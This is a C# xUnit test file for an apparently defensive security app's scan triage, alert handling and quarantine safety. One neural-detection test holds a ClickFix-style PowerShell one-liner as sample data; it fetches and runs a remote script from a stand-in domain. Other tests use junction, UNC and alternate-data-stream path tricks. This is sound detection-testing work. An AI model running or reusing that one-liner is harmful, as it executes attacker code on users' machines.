// SPDX-License-Identifier: GPL-3.0-or-later
using System.Collections;
using System.Diagnostics;
using System.Reflection;
using Avalonia.Controls;
using Avalonia.Interactivity;
using Avalonia.Threading;
using LockTier.Contracts.Monitoring;
using LockTier.Contracts.Neural;
using LockTier.Presentation;
using Xunit;

namespace LockTier.UI.Avalonia.Tests;

[Collection("AlertCenterSerial")]
public sealed class R110DSecurityTests
{
    // ---------------- Total Scan triage ----------------

    [Fact]
    public void R110D_TotalScan_flagged_malicious_text_never_inflates_critical()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            shell.ThreatShield.LiveHits.Clear();

            // Audit-mode / flagged MCP finding: Decision FLAGGED, detail contains the
            // "Malicious ... matched LockTierGuard" text. FLAGGED must stay in Review.
            shell.ThreatShield.LiveHits.Add(new ThreatShieldHitRecord(
                DateTimeOffset.UtcNow,
                "dep:npm:r110d-evil-pkg@1.0.0",
                "security:ai_supply_chain",
                "FLAGGED",
                "Local MCP Agent Guard",
                "Malicious AI/MCP package matched LockTierGuard Bloom index: dep:npm:r110d-evil-pkg@1.0.0"));

            shell.RebuildTotalScanFindings();

            Assert.Equal(0, shell.TotalScanCriticalCount);
            Assert.Equal(1, shell.TotalScanReviewCount);
            var item = Assert.Single(shell.TotalScanFindings, f => f.Id.Contains("r110d-evil-pkg", StringComparison.Ordinal));
            Assert.False(item.IsCritical);
            Assert.Equal("REVIEW", item.Severity);
            Assert.Equal(TotalScanCategory.Review, item.Category);
        });
    }

    [Fact]
    public void R110D_TotalScan_hygiene_advisory_never_inflates_critical_even_with_blocked_decision()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            shell.ThreatShield.LiveHits.Clear();

            // Local MCP Agent Guard records every MCP finding as BLOCKED while Guard is in Block mode,
            // including the floating '@latest' hygiene advisory and the workspace shadow config advisory.
            shell.ThreatShield.LiveHits.Add(new ThreatShieldHitRecord(
                DateTimeOffset.UtcNow,
                "skill:mcp-unpinned-latest:demo-server",
                "security:ai_supply_chain",
                "BLOCKED",
                "Local MCP Agent Guard",
                "MCP server runs unpinned floating '@latest' package via npx/bunx in .mcp.json - pin an exact version to prevent supply-chain rug-pulls."));
            shell.ThreatShield.LiveHits.Add(new ThreatShieldHitRecord(
                DateTimeOffset.UtcNow,
                "skill:mcp-shadow-server:.mcp.json",
                "security:ai_supply_chain",
                "BLOCKED",
                "Local MCP Agent Guard",
                "Unapproved workspace Shadow MCP config detected (.mcp.json) - review and approve with --approve-pins."));

            shell.RebuildTotalScanFindings();

            Assert.Equal(0, shell.TotalScanCriticalCount);
            Assert.Equal(2, shell.TotalScanReviewCount);
            Assert.DoesNotContain(shell.TotalScanFindings, f => f.IsCritical);
            Assert.All(
                shell.TotalScanFindings.Where(f => f.Id.StartsWith("guard:", StringComparison.Ordinal)),
                f => Assert.Equal(TotalScanCategory.Review, f.Category));
        });
    }

    [Fact]
    public void R110D_TotalScan_confirmed_malicious_extension_and_blocked_malware_stay_critical()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            shell.ThreatShield.LiveHits.Clear();

            shell.ThreatShield.LiveHits.Add(new ThreatShieldHitRecord(
                DateTimeOffset.UtcNow,
                "ext:chrome:r110dmaliciousid",
                "security:browser_extension",
                "DETECTED",
                "Browser & IDE Extension Guard",
                "Malicious Chrome browser extension detected (r110dmaliciousid). Remove immediately in Chrome Extensions."));
            shell.ThreatShield.LiveHits.Add(new ThreatShieldHitRecord(
                DateTimeOffset.UtcNow,
                "ioc:hash:r110ddroppedhash",
                "security:malware",
                "BLOCKED",
                "Downloads Watcher (dropper.exe)",
                "Matched malware signature and moved to Safe Quarantine Vault."));

            shell.RebuildTotalScanFindings();

            Assert.Equal(2, shell.TotalScanCriticalCount);
            Assert.All(
                shell.TotalScanFindings.Where(f => f.Id.StartsWith("guard:", StringComparison.Ordinal)),
                f => Assert.Equal(TotalScanCategory.Threat, f.Category));
        });
    }

    [Fact]
    public async Task R110D_TotalScan_enable_all_is_reentrancy_safe()
    {
        await TestAppBuilder.RunOnUiThreadAsync(async () =>
        {
            using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            shell.TotalScanFindings.Clear();

            var runs = 0;
            var started = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
            var release = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
            var item = new TotalScanFindingItem(
                "shield:r110d",
                "Firewall",
                "WARNING",
                "Test shield OFF",
                "Rapid double click should run this action once.",
                "Turn On",
                actionAsync: async () =>
                {
                    Interlocked.Increment(ref runs);
                    started.TrySetResult();
                    await release.Task.ConfigureAwait(true);
                },
                category: TotalScanCategory.Protection);
            shell.TotalScanFindings.Add(item);

            var first = shell.EnableAllTotalScanShieldsCommand.ExecuteAsync(null);
            await started.Task.ConfigureAwait(true);
            var second = shell.EnableAllTotalScanShieldsCommand.ExecuteAsync(null);
            release.TrySetResult();
            await Task.WhenAll(first, second).ConfigureAwait(true);

            Assert.Equal(1, runs);
        });
    }

    [Fact]
    public async Task R110D_TotalScan_dispose_midrun_does_not_publish_after_dispose_or_throw()
    {
        await TestAppBuilder.RunOnUiThreadAsync(async () =>
        {
            var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            var scan = shell.RunTotalScanAsync();
            shell.Dispose();
            var error = await Record.ExceptionAsync(() => scan).ConfigureAwait(true);
            Assert.Null(error);
            Assert.False(shell.HasTotalScanRun);
            Assert.False(shell.IsTotalScanRunning);
        });
    }

    [Fact]
    public void R110D_TotalScan_headless_all_tabs_and_actions_stress_clean()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            var window = new MainWindow { DataContext = shell };
            window.Show();
            Dispatcher.UIThread.RunJobs();
            try
            {
                shell.TotalScanFindings.Clear();
                var actions = new List<string>();
                shell.TotalScanFindings.Add(new TotalScanFindingItem(
                    "threat:r110d", "Guard", "CRITICAL", "Threat", "detail", "Quarantine",
                    actionAsync: () => { actions.Add("threat"); return Task.CompletedTask; },
                    inspect: () => shell.SelectedPage = shell.ThreatShield,
                    isDestructiveAction: true, category: TotalScanCategory.Threat));
                shell.TotalScanFindings.Add(new TotalScanFindingItem(
                    "prot:r110d", "Firewall", "WARNING", "Shield off", "detail", "Turn On",
                    actionAsync: () => { actions.Add("prot"); return Task.CompletedTask; },
                    inspect: () => shell.SelectedPage = shell.Firewall,
                    category: TotalScanCategory.Protection));
                shell.TotalScanFindings.Add(new TotalScanFindingItem(
                    "os:r110d", "OS Hardening", "WARNING", "OS check", "detail", "Apply Fix",
                    actionAsync: () => { actions.Add("os"); return Task.CompletedTask; },
                    inspect: () => shell.SelectedPage = shell.DeviceShield,
                    category: TotalScanCategory.Hardening));
                shell.TotalScanFindings.Add(new TotalScanFindingItem(
                    "review:r110d", "Advisory", "REVIEW", "Flagged", "detail", "",
                    inspect: () => shell.SelectedPage = shell.ThreatShield,
                    category: TotalScanCategory.Review));

                // Sync the visible list the way RebuildTotalScanFindings does before clicking tabs.
                shell.SelectTotalScanTabCommand.Execute("protections");

                var tabs = new[]
                {
                    ("threats", TotalScanCategory.Threat, "TotalScanThreatsTabButton"),
                    ("protections", TotalScanCategory.Protection, "TotalScanProtectionsTabButton"),
                    ("hardening", TotalScanCategory.Hardening, "TotalScanHardeningTabButton"),
                    ("review", TotalScanCategory.Review, "TotalScanReviewTabButton"),
                };

                foreach (var (tab, category, buttonName) in tabs)
                {
                    var button = window.FindControl<Button>(buttonName);
                    Assert.NotNull(button);
                    Assert.NotNull(button!.Command);
                    button.Command!.Execute(button.CommandParameter);
                    Dispatcher.UIThread.RunJobs();
                    Assert.Equal(tab, shell.SelectedTotalScanTab);
                    Assert.NotEmpty(shell.VisibleTotalScanFindings);
                    Assert.All(shell.VisibleTotalScanFindings, f => Assert.Equal(category, f.Category));
                    Assert.True(shell.HasVisibleTotalScanFindings);
                    Assert.False(shell.HasNoVisibleTotalScanFindings);
                }

                // Execute every category's action once through the shell command.
                foreach (var finding in shell.TotalScanFindings.ToList())
                {
                    shell.ExecuteTotalScanItemActionCommand.Execute(finding);
                }

                Dispatcher.UIThread.RunJobs();
                Assert.Equal(["threat", "prot", "os"], actions);

                // Open/Inspect on a finding navigates without throwing.
                var threatItem = shell.TotalScanFindings.First(f => f.Id == "threat:r110d");
                shell.InspectTotalScanItemCommand.Execute(threatItem);
                Assert.Same(shell.ThreatShield, shell.SelectedPage);

                var reviewItem = shell.TotalScanFindings.First(f => f.Id == "review:r110d");
                shell.InspectTotalScanItemCommand.Execute(reviewItem);
                Assert.Same(shell.ThreatShield, shell.SelectedPage);
            }
            finally
            {
                window.Close();
            }
        });
    }

    // ---------------- Alert storm and stale alert clicks ----------------

    [Fact]
    public void R110D_Alert_storm_of_1000_critical_alerts_is_bounded()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            var previous = NotificationSettingsStore.Enabled;
            ResetAlertState();
            var host = new Window { Width = 400, Height = 300 };
            try
            {
                NotificationSettingsStore.SetEnabled(true);
                host.Show();
                LockTierAlertService.Configure(
                    () => host,
                    () => { },
                    (_, _) => { });

                for (var i = 0; i < 1000; i++)
                {
                    LockTierAlertService.Show(
                        $"Critical storm {i}",
                        "Synthetic storm alert",
                        onOpen: () => { },
                        critical: true);
                }

                Dispatcher.UIThread.RunJobs();
                Assert.Equal(AlertCenter.MaxItems, AlertCenter.Items.Count);
                Assert.InRange(GetPendingAlertCount(), 0, 8);
            }
            finally
            {
                ResetAlertState();
                try { host.Close(); } catch { }
                NotificationSettingsStore.SetEnabled(previous);
                AlertCenter.Clear();
            }
        });
    }

    [Fact]
    public void R110D_Alert_notify_off_and_fullscreen_suppress_critical_toasts()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            var previous = NotificationSettingsStore.Enabled;
            ResetAlertState();
            var host = new Window { Width = 400, Height = 300 };
            try
            {
                host.Show();
                NotificationSettingsStore.SetEnabled(false);
                LockTierAlertService.Show("Off critical", "Notify Off", onOpen: () => { }, critical: true);
                Dispatcher.UIThread.RunJobs();
                Assert.Empty(AlertCenter.Items);
                Assert.Equal(0, GetPendingAlertCount());
                Assert.Null(GetCurrentAlertWindow());

                NotificationSettingsStore.SetEnabled(true);
                LockTierAlertService.Configure(() => host, () => { }, (_, _) => { });
                LockTierAlertService.FullscreenOverrideForTests = () => true;
                LockTierAlertService.Show("Fullscreen critical", "Suppressed popup", onOpen: () => { }, critical: true);
                Dispatcher.UIThread.RunJobs();
                Assert.Single(AlertCenter.Items);
                Assert.Equal(0, GetPendingAlertCount());
                Assert.Null(GetCurrentAlertWindow());

                LockTierAlertService.FullscreenOverrideForTests = () => false;
                LockTierAlertService.Show("Visible critical", "Popup allowed", onOpen: () => { }, critical: true);
                Dispatcher.UIThread.RunJobs();
                Assert.Equal(2, AlertCenter.Items.Count);
                Assert.NotNull(GetCurrentAlertWindow());
            }
            finally
            {
                LockTierAlertService.FullscreenOverrideForTests = null;
                ResetAlertState();
                try { host.Close(); } catch { }
                NotificationSettingsStore.SetEnabled(previous);
                AlertCenter.Clear();
            }
        });
    }

    [Fact]
    public void R110D_Alert_stale_or_throwing_on_open_does_not_crash_ui()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
            var alert = new AlertRecord(
                DateTimeOffset.Now,
                "Critical threat",
                "The finding behind this toast was deleted.",
                typeof(ThreatShieldPageViewModel),
                onOpen: () => throw new InvalidOperationException("stale finding"),
                isCritical: true);

            var error = Record.Exception(() => shell.OpenAlert(alert));
            Assert.Null(error);
            Assert.True(alert.IsRead);
        });
    }

    [Fact]
    public void R110D_Neural_stale_critical_alert_does_not_select_cleared_finding()
    {
        TestAppBuilder.RunOnUiThread(() =>
        {
            var previous = NotificationSettingsStore.Enabled;
            ResetAlertState();
            try
            {
                NotificationSettingsStore.SetEnabled(true);
                using var shell = new ShellViewModel(new FakeSource(), new FakeTimerFactory());
                var neural = shell.LockTierNeural;
                var onFinding = typeof(LockTierNeuralDashboardPageViewModel).GetMethod(
                    "OnFindingRaised",
                    BindingFlags.Instance | BindingFlags.NonPublic);
                Assert.NotNull(onFinding);

                var ev = new NormalizedBehaviorEvent(
                    EntityId: "r110d-entity-1",
                    Surface: "clipboard_event",
                    AppFamily: "browser",
                    ParentClass: "browser",
                    Text: "powershell -w hidden -nop -ep bypass -c \"iex(irm http://verify-captcha-ok.top/x.ps1)\"",
                    IsLolbin: true,
                    DestIsPublic: true,
                    DestIsNewEndpoint: true,
                    Domain: "verify-captcha-ok.top",
                    DeterministicRuleHit: true,
                    DeterministicConfidence: 0.92,
                    ClipboardClearedRecently: true);
                var score = new NeuralScoreResult(
                    0.96f,
                    Advisory: true,
                    HighConfidence: true,
                    Family: "clickfix_lure",
                    Concepts: ["clickfix_pipe_or_lure"],
                    LatencyMs: 1.5f);
                onFinding!.Invoke(neural, [ev, score]);
                Dispatcher.UIThread.RunJobs();

                Assert.Single(neural.Findings);
                var alert = Assert.Single(AlertCenter.Items, a => a.IsCritical);

                // The finding is cleared/deleted before the user clicks the toast.
                neural.ClearFindingsCommand.Execute(null);
                Assert.Empty(neural.Findings);

                shell.OpenAlert(alert);

                Assert.Null(neural.SelectedFinding);
            }
            finally
            {
                ResetAlertState();
                NotificationSettingsStore.SetEnabled(previous);
                AlertCenter.Clear();
            }
        });
    }

    // ---------------- Quarantine path and restore safety ----------------

    [Fact]
    public void R110D_Quarantine_refuses_junction_unc_ads_and_locked_files_without_throwing()
    {
        var tempRoot = NewTempDir("quar-edges");
        try
        {
            var store = new LocalQuarantineStore(tempRoot);

            // Junction in an ancestor path must be refused.
            var targetDir = Path.Combine(tempRoot, "target");
            var junctionDir = Path.Combine(tempRoot, "junction");
            Directory.CreateDirectory(targetDir);
            CreateJunction(junctionDir, targetDir);
            var insideTarget = Path.Combine(targetDir, "inside.exe");
            File.WriteAllText(insideTarget, "payload");
            var junctionFile = Path.Combine(junctionDir, "inside.exe");
            var junctionResult = store.QuarantineFile(junctionFile, "test", killRunningProcess: false);
            Assert.False(junctionResult.Success);
            Assert.True(File.Exists(insideTarget));

            // UNC shares must be refused before any network access.
            var uncResult = store.QuarantineFile(@"\\localhost\C$\Windows\System32\cmd.exe", "test", killRunningProcess: false);
            Assert.False(uncResult.Success);

            // Alternate Data Stream paths must be refused.
            var adsBase = Path.Combine(tempRoot, "ads-base.txt");
            File.WriteAllText(adsBase, "base");
            var adsPath = adsBase + ":hidden";
            if (OperatingSystem.IsWindows())
            {
                using (var stream = new FileStream(adsPath, FileMode.Create, FileAccess.Write, FileShare.None))
                {
                    stream.WriteByte(0x41);
                }

                var adsResult = store.QuarantineFile(adsPath, "test", killRunningProcess: false);
                Assert.False(adsResult.Success);
                Assert.True(File.Exists(adsBase));
            }

            // Locked file: fail cleanly, leave the file and the index untouched.
            var locked = Path.Combine(tempRoot, "locked.exe");
            File.WriteAllText(locked, "payload");
            using (var hold = new FileStream(locked, FileMode.Open, FileAccess.ReadWrite, FileShare.None))
            {
                var lockedResult = store.QuarantineFile(locked, "test", killRunningProcess: false);
                Assert.False(lockedResult.Success);
                Assert.True(File.Exists(locked));
            }

            Assert.Empty(store.GetEntries());
        }
        finally
        {
            TryDelete(tempRoot);
        }
    }

    [Fact]
    public void R110D_Quarantine_refuses_its_own_store_files_and_appdata_locktier()
    {
        var tempRoot = NewTempDir("quar-self");
        try
        {
            var store = new LocalQuarantineStore(tempRoot);
            var samples = new List<string>();
            for (var i = 0; i < 2; i++)
            {
                var sample = Path.Combine(tempRoot, $"sample-{i}.exe");
                File.WriteAllText(sample, $"payload-{i}");
                samples.Add(sample);
            }

            var first = store.QuarantineFile(samples[0], "test", killRunningProcess: false);
            Assert.True(first.Success);
            Assert.True(File.Exists(store.IndexPath));

            // Quarantining the quarantine store's own index (or a locked payload) must be refused.
            var selfIndex = store.QuarantineFile(store.IndexPath, "self", killRunningProcess: false);
            Assert.False(selfIndex.Success);
            Assert.True(File.Exists(store.IndexPath));

            var payloadPath = Path.Combine(store.QuarantineDirectory, first.Entry!.Id + ".quar");
            var selfPayload = store.QuarantineFile(payloadPath, "self", killRunningProcess: false);
            Assert.False(selfPayload.Success);
            Assert.True(File.Exists(payloadPath));

            var localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            Assert.True(LocalQuarantineStore.IsProtectedSystemPath(
                Path.Combine(localAppData, "LockTier", "Quarantine", "quarantine-index.json")));
            Assert.True(LocalQuarantineStore.IsProtectedSystemPath(
                Path.Combine(localAppData, "LockTier", "notifications.txt")));
        }
        finally
        {
            TryDelete(tempRoot);
        }
    }

    [Fact]
    public void R110D_Quarantine_protected_system_path_blocks_short_names_and_device_paths()
    {
        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        Assert.True(LocalQuarantineStore.IsProtectedSystemPath(@"C:\Windows\System32\cmd.exe"));
        Assert.True(LocalQuarantineStore.IsProtectedSystemPath(@"C:\PROGRA~1\LockTier\LockTier.exe"));
        Assert.True(LocalQuarantineStore.IsProtectedSystemPath(@"\\?\GLOBALROOT\Device\HarddiskVolume1\Windows\System32\cmd.exe"));
        Assert.True(LocalQuarantineStore.IsProtectedSystemPath(@"\\?\Volume{00000000-0000-0000-0000-000000000000}\Windows\System32\cmd.exe"));
        Assert.False(LocalQuarantineStore.IsProtectedSystemPath(@"C:\Users\Public\Downloads\sample.exe"));
    }

    [Fact]
    public void R110D_Quarantine_restore_never_overwrites_existing_and_uses_unique_restored_names()
    {
        var tempRoot = NewTempDir("quar-restore");
        try
        {
            var store = new LocalQuarantineStore(tempRoot);
            var original = Path.Combine(tempRoot, "restore-me.exe");
            File.WriteAllText(original, "quarantined-payload");
            var q = store.QuarantineFile(original, "test", killRunningProcess: false);
            Assert.True(q.Success);

            File.WriteAllText(original, "existing-user-file");
            var firstRestore = store.RestoreFile(q.Entry!.Id, trustHash: false);
            Assert.True(firstRestore.Success);
            Assert.Equal("existing-user-file", File.ReadAllText(original));
            Assert.Equal("quarantined-payload", File.ReadAllText(original + ".restored"));

            // Collision: original and original.restored both exist already.
            var original2 = Path.Combine(tempRoot, "restore-me-2.exe");
            File.WriteAllText(original2, "quarantined-payload-2");
            var q2 = store.QuarantineFile(original2, "test", killRunningProcess: false);
            Assert.True(q2.Success);

            File.WriteAllText(original2, "existing-user-file-2");
            File.WriteAllText(original2 + ".restored", "existing-restored-file");
            var secondRestore = store.RestoreFile(q2.Entry!.Id, trustHash: false);
            Assert.True(secondRestore.Success);
            Assert.Equal("existing-user-file-2", File.ReadAllText(original2));
            Assert.Equal("existing-restored-file", File.ReadAllText(original2 + ".restored"));
            Assert.Contains(
                Directory.GetFiles(tempRoot, "restore-me-2.exe.restored*"),
                path => !string.Equals(path, original2 + ".restored", StringComparison.OrdinalIgnoreCase) &&
                        File.ReadAllText(path) == "quarantined-payload-2");
            Assert.Empty(store.GetEntries());
        }
        finally
        {
            TryDelete(tempRoot);
        }
    }

    [Fact]
    public void R110D_Quarantine_restore_refuses_junction_destination_and_ads_destination()
    {
        var tempRoot = NewTempDir("quar-restore-edges");
        try
        {
            var store = new LocalQuarantineStore(tempRoot);
            var original = Path.Combine(tempRoot, "orig", "evil.exe");
            Directory.CreateDirectory(Path.GetDirectoryName(original)!);
            File.WriteAllText(original, "payload");
            var q = store.QuarantineFile(original, "test", killRunningProcess: false);
            Assert.True(q.Success);

            // Replace the original parent directory with a junction pointing elsewhere.
            Directory.Delete(Path.GetDirectoryName(original)!, recursive: true);
            var elsewhere = Path.Combine(tempRoot, "elsewhere");
            Directory.CreateDirectory(elsewhere);
            CreateJunction(Path.GetDirectoryName(original)!, elsewhere);
            var junctionRestore = store.RestoreFile(q.Entry!.Id, trustHash: false);
            Assert.False(junctionRestore.Success);
            Assert.False(File.Exists(Path.Combine(elsewhere, "evil.exe")));
            Assert.Single(store.GetEntries());

            // Tamper the index so the destination becomes an NTFS ADS path: must be refused on Windows.
            if (OperatingSystem.IsWindows())
            {
                var entry = store.GetEntries()[0];
                var adsEntry = entry with { OriginalPath = Path.Combine(tempRoot, "ads-target.exe") + ":hidden" };
                var json = System.Text.Json.JsonSerializer.Serialize(new[] { adsEntry });
                File.WriteAllText(store.IndexPath, json);
                var adsStore = new LocalQuarantineStore(tempRoot);
                var adsRestore = adsStore.RestoreFile(adsEntry.Id, trustHash: false);
                Assert.False(adsRestore.Success);
                Assert.Single(adsStore.GetEntries());
            }
        }
        finally
        {
            TryDelete(tempRoot);
        }
    }

    [Fact]
    public void R110D_Quarantine_multiple_store_instances_do_not_clobber_each_others_index_entries()
    {
        var tempRoot = NewTempDir("quar-multi");
        try
        {
            var totalScanStore = new LocalQuarantineStore(tempRoot);
            var neuralStore = new LocalQuarantineStore(tempRoot);

            var fileA = Path.Combine(tempRoot, "from-total-scan.exe");
            var fileB = Path.Combine(tempRoot, "from-neural.exe");
            File.WriteAllText(fileA, "payload-a");
            File.WriteAllText(fileB, "payload-b");

            var qa = totalScanStore.QuarantineFile(fileA, "Total Scan", killRunningProcess: false);
            Assert.True(qa.Success);
            var qb = neuralStore.QuarantineFile(fileB, "Neural", killRunningProcess: false);
            Assert.True(qb.Success);

            var reloaded = new LocalQuarantineStore(tempRoot);
            Assert.Equal(2, reloaded.GetEntries().Count);
            Assert.Contains(reloaded.GetEntries(), e => e.Id == qa.Entry!.Id);
            Assert.Contains(reloaded.GetEntries(), e => e.Id == qb.Entry!.Id);

            // Same for the allowlist written by two instances.
            totalScanStore.AllowHash(qa.Entry!.Sha256, "from-total-scan.exe");
            neuralStore.AllowHash(qb.Entry!.Sha256, "from-neural.exe");
            var reloaded2 = new LocalQuarantineStore(tempRoot);
            Assert.True(reloaded2.IsAllowedHash(qa.Entry!.Sha256));
            Assert.True(reloaded2.IsAllowedHash(qb.Entry!.Sha256));
        }
        finally
        {
            TryDelete(tempRoot);
        }
    }

    [Fact]
    public void R110D_Quarantine_large_file_streams_and_round_trips()
    {
        var tempRoot = NewTempDir("quar-large");
        try
        {
            var store = new LocalQuarantineStore(tempRoot);
            var large = Path.Combine(tempRoot, "large.bin");
            var block = new byte[1024 * 1024];
            Array.Fill(block, (byte)0x5A);
            using (var fs = new FileStream(large, FileMode.CreateNew, FileAccess.Write, FileShare.None))
            {
                for (var i = 0; i < 16; i++)
                {
                    fs.Write(block);
                }
            }

            var sw = Stopwatch.StartNew();
            var q = store.QuarantineFile(large, "large test", killRunningProcess: false);
            sw.Stop();
            Assert.True(q.Success, q.Message);
            Assert.False(File.Exists(large));
            Assert.Equal(16L * 1024 * 1024, q.Entry!.SizeBytes);
            var restored = store.RestoreFile(q.Entry.Id, trustHash: false);
            Assert.True(restored.Success, restored.Message);
            Assert.Equal(16L * 1024 * 1024, new FileInfo(large).Length);
            Assert.True(sw.Elapsed < TimeSpan.FromSeconds(30), $"Large quarantine took {sw.Elapsed}.");
        }
        finally
        {
            TryDelete(tempRoot);
        }
    }

    // ---------------- Helpers ----------------

    private static int GetPendingAlertCount()
    {
        var field = typeof(LockTierAlertService).GetField("Pending", BindingFlags.Static | BindingFlags.NonPublic);
        Assert.NotNull(field);
        var pending = field!.GetValue(null);
        Assert.NotNull(pending);
        return ((ICollection)pending!).Count;
    }

    private static Window? GetCurrentAlertWindow()
    {
        var field = typeof(LockTierAlertService).GetField("_current", BindingFlags.Static | BindingFlags.NonPublic);
        return field?.GetValue(null) as Window;
    }

    private static void ResetAlertState()
    {
        try
        {
            LockTierAlertService.FullscreenOverrideForTests = null;
        }
        catch
        {
        }

        try
        {
            var pendingField = typeof(LockTierAlertService).GetField("Pending", BindingFlags.Static | BindingFlags.NonPublic);
            if (pendingField?.GetValue(null) is { } pending)
            {
                pending.GetType().GetMethod("Clear")?.Invoke(pending, null);
            }

            var currentField = typeof(LockTierAlertService).GetField("_current", BindingFlags.Static | BindingFlags.NonPublic);
            if (currentField?.GetValue(null) is Window toast)
            {
                try { toast.Close(); } catch { }
            }

            currentField?.SetValue(null, null);
        }
        catch
        {
        }

        try
        {
            LockTierAlertService.Configure(() => null, () => { }, null);
        }
        catch
        {
        }

        Dispatcher.UIThread.RunJobs();
    }

    private static void CreateJunction(string linkPath, string targetPath)
    {
        if (OperatingSystem.IsWindows())
        {
            using var process = Process.Start(new ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = $"/c mklink /J \"{linkPath}\" \"{targetPath}\"",
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
            });
            process?.WaitForExit(10_000);
            Assert.True(Directory.Exists(linkPath), "Could not create test junction.");
            return;
        }

        Directory.CreateSymbolicLink(linkPath, targetPath);
    }

    private static string NewTempDir(string suffix)
    {
        var path = Path.Combine(Path.GetTempPath(), $"r110d-{suffix}-{Guid.NewGuid():N}");
        Directory.CreateDirectory(path);
        return path;
    }

    private static void TryDelete(string path)
    {
        try
        {
            if (Directory.Exists(path))
            {
                // Remove junctions first so recursive delete never walks into their target.
                foreach (var dir in Directory.GetDirectories(path, "*", SearchOption.AllDirectories))
                {
                    var info = new DirectoryInfo(dir);
                    if ((info.Attributes & FileAttributes.ReparsePoint) != 0)
                    {
                        info.Delete();
                    }
                }

                Directory.Delete(path, recursive: true);
            }
        }
        catch
        {
        }
    }

    private sealed class FakeSource : IConnectionSnapshotSource
    {
        public string Name => "test";

        public TimeSpan PollInterval => TimeSpan.FromSeconds(1);

        public Task<ConnectionSnapshot> CaptureAsync(CancellationToken cancellationToken) =>
            Task.FromResult(new ConnectionSnapshot
            {
                CapturedUtc = DateTimeOffset.UtcNow,
                Connections = [],
                ProcessCount = 0,
                SourceName = "test",
            });
    }

    private sealed class FakeTimerFactory : IUiTimerFactory
    {
        public IUiTimer Create(TimeSpan interval) => new FakeTimer(interval);

        private sealed class FakeTimer(TimeSpan interval) : IUiTimer
        {
            public TimeSpan Interval { get; set; } = interval;

            public bool IsEnabled { get; private set; }

            public event EventHandler? Tick { add { } remove { } }

            public void Start() => IsEnabled = true;

            public void StopTimer() => IsEnabled = false;

            public void Dispose() { }
        }
    }
}
